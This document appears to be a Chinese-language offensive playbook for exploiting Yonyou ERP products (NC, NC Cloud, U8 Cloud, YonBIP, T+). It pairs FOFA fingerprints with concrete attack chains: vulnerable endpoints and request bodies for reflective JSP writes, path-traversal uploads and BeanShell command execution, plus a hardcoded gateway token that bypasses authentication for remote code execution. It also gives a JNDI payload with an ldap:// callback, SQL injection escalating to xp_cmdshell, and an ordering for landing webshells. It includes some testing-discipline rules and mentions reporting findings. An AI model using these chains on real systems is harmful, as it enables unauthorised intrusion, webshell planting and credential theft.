# 快打链产品篇：用友（Yonyou NC/NC Cloud/U8 Cloud/YonBIP/T+）

> 来源: round16 外部研究 2026-11-14（原料 research-quickchain-domestic §一（运维工作区 samples），来源清单见原料附；口径对齐 product-quickchain-guide.md：不写 key 值、不写完整武器化构造）。
> 谱系防混：**e-cology/e-office 是致远不是用友**。NC=传统 Java ERP；NCC/U8C=云化；T+=畅捷通。

## 1. 指纹（三对一：先定产品线再选链）

| 特征 | 判定 | 首打 |
|---|---|---|
| `header="UAP-Server"` / `title="数字化工作台"` / `/yonbip/`、`/iuap/` 路径 | YonBIP | PMCloudDriveProjectStateServlet JNDI → yonbiplogin 文件读 |
| `body="logo/images/"` / `title="Yonyou NC"` / `body="UFIDA NC"` | NC / NCC | jsinvoke 写 JSP → uploadChunk 穿越 |
| `title=="U8C"` / `app="用友-U8-Cloud"` / `/u8c_web` 上下文 | U8 Cloud | NCCloudGatewayServlet → ServiceDispatcher+IFileTrans |
| `/tplus/` 前缀可达 | 畅捷通 T+ | keyEdit.aspx 判注入 → Upload.aspx |
| `body="/images/u9-work-mobile.png"` | U9 Cloud | DynamaticExport.aspx 文件读 |

FOFA 补充：`app="用友-NC-Cloud"`；FS 登录页加 `icon_hash="1596996317"`；BeanShell 面 `icon_hash="1085941792"`。

## 2. 高价值链（形态级）

### 2.1 NC/NCC——jsinvoke 反射写 JSP（CNVD-C-2023-76801 家族，2024-2025 仍有效）
1. `POST /uapjs/jsinvoke/?action=invoke`，body 为 JSON（`serviceName`/`methodName`/`parameters`），公开形态用 `nc.itf.iufo.IBaseSPService` + `saveXStreamConfig` 落 `webapps/nc_web/c0nf1g.jsp`
2. 二次触发：`POST /c0nf1g.jsp?error=bsh.Interpreter`，`cmd` 带命令
- **判别**：落地文件可访问且输出可控=中；接口 200 但落地 404=未中（只算指纹确认）

### 2.2 U8C——NCCloudGatewayServlet 命令执行（QVD-2025-37484）
- `POST /servlet/NCCloudGatewayServlet`，头 `gatewaytoken: TJ6RT-3FVCB-DPYP8-XF7QM-96FV3`（公开固定 token=网关鉴权可绕）；反射调用任意方法 → RCE；同源带出 IPFxxFileService 任意上传（AVD-2025-1818190）
- 2025-09 起被用于勒索/挖矿（阿里云态势），优先打、优先报

### 2.3 U8C——ServiceDispatcher 硬编码 seed 链（2025-08 公开）
- 入口 `/ServiceDispatcherServlet` 的 `execCall`；Token=`SHA1(userCode+tokenSeed)`，seed 取 `ierp/bin/token/tokenSeed.conf` 且装前后不变；命中可信列表可跳过校验
- 组合：`className=nc.itf.hr.tools.IFileTrans`、`method=uploadFile`，参数二写 `webapps/u8c_web/<name>.jsp` → 访问即中

### 2.4 NC——BshServlet（CNVD-2021-30167，老而稳）
- `/servlet/~ic/bsh.servlet.BshServlet` BeanShell 直执行；同族：NCMessageServlet/actionhandlerservlet 反序列化、IMetaWebService4BqCloud SOAP 注入

### 2.5 上传面家族（写 shell 主力）
`uploadChunk?fileGuid=/../../../nccloud/`（分片穿越）；`importExcelTemplate`（NC63/65，2025-11 复现）；`/service/nccloudfiles`（厂商建议直接拦）；`importhttpscer`；`/service/esnserver`（U8C 前台上传→RCE）；T+ `SM/SetupAccount/Upload.aspx`。

### 2.6 JNDI（NCC/BIP）
`POST /service/~pim/PMCloudDriveProjectStateServlet`，`{"data_source":"ldap://<回连>","user":""}`——只认 Collaborator/DNSLog 回连（见 `references/playbooks/oob-detection.md`），200 一律不算。

### 2.7 SQL 注入兜底面（无 RCE 时出货）
`/portal/pt/servlet/getFormItem/doPost`（CNVD-2025-06710）；`/portal/pt/oacoSchedulerEvents/listUserSharingEvents`（Oracle `UTL_INADDR` 带外）；`/portal/pt/baplink/content`；`oncelogin/getAuth`（NC65）；`task/process`、`/ebvp/infopub/warningDetailInfo` 可接 `xp_cmdshell`。
判别：布尔/时间稳定差异才算；大量接口「参数被忽略」回 200 无差异=假点。

### 2.8 其它
U8C FileServlet 任意文件读（`/servlet/nc.bs.hr.tools.trans.FileServlet`，泄 DB 口令）；U9 `DynamaticExport.aspx?filePath=../../..`；`/uapws/index.jsp` 控制台密码绕过（改包 0→1 或默认口令（二手信源，值不内嵌、实机确认））。

## 3. 链序（编排）

指纹分流（§1）→ NC/NCC：jsinvoke → uploadChunk → nccloudfiles → 注入兜底；U8C：GatewayServlet → ServiceDispatcher/IFileTrans → esnserver → FileServlet；BIP：PMCloudDrive JNDI → yonbiplogin 读 → 2312 注入。

## 4. 判别与定级

| 链 | 算中 | 定级 | 否决 |
|---|---|---|---|
| jsinvoke/上传/Gateway/Dispatcher | 落地可访问可执行 / 命令输出 | 高危（未授权 RCE） | 接口 200 但落地 404、无命令副作用 |
| JNDI | OOB 回连 | 高危 | 无回连 200 |
| SQL 注入 | 稳定差异/带外命中 | 中高（xp_cmdshell 升高） | 200 无差异 |
| 文件读 | 读到 passwd/配置/DB 口令 | 中危（口令可升） | 固定错误页 |

## 5. 纪律

- 默认口令类（123456）单发验证即收，不字典爆破；
- 上传类先传无害标记文件（内容 `poc-mark`）验证落地，不直接落 shell；
- `[路径未公开]` 的条目（pubsmsservlet 反序列化 QVD-2025-39606 等）只做「接口可达性+版本」记录，不瞎猜路径硬打；
- 版本判定优先于漏洞尝试（logo/路径形态/`logo/images/`）。
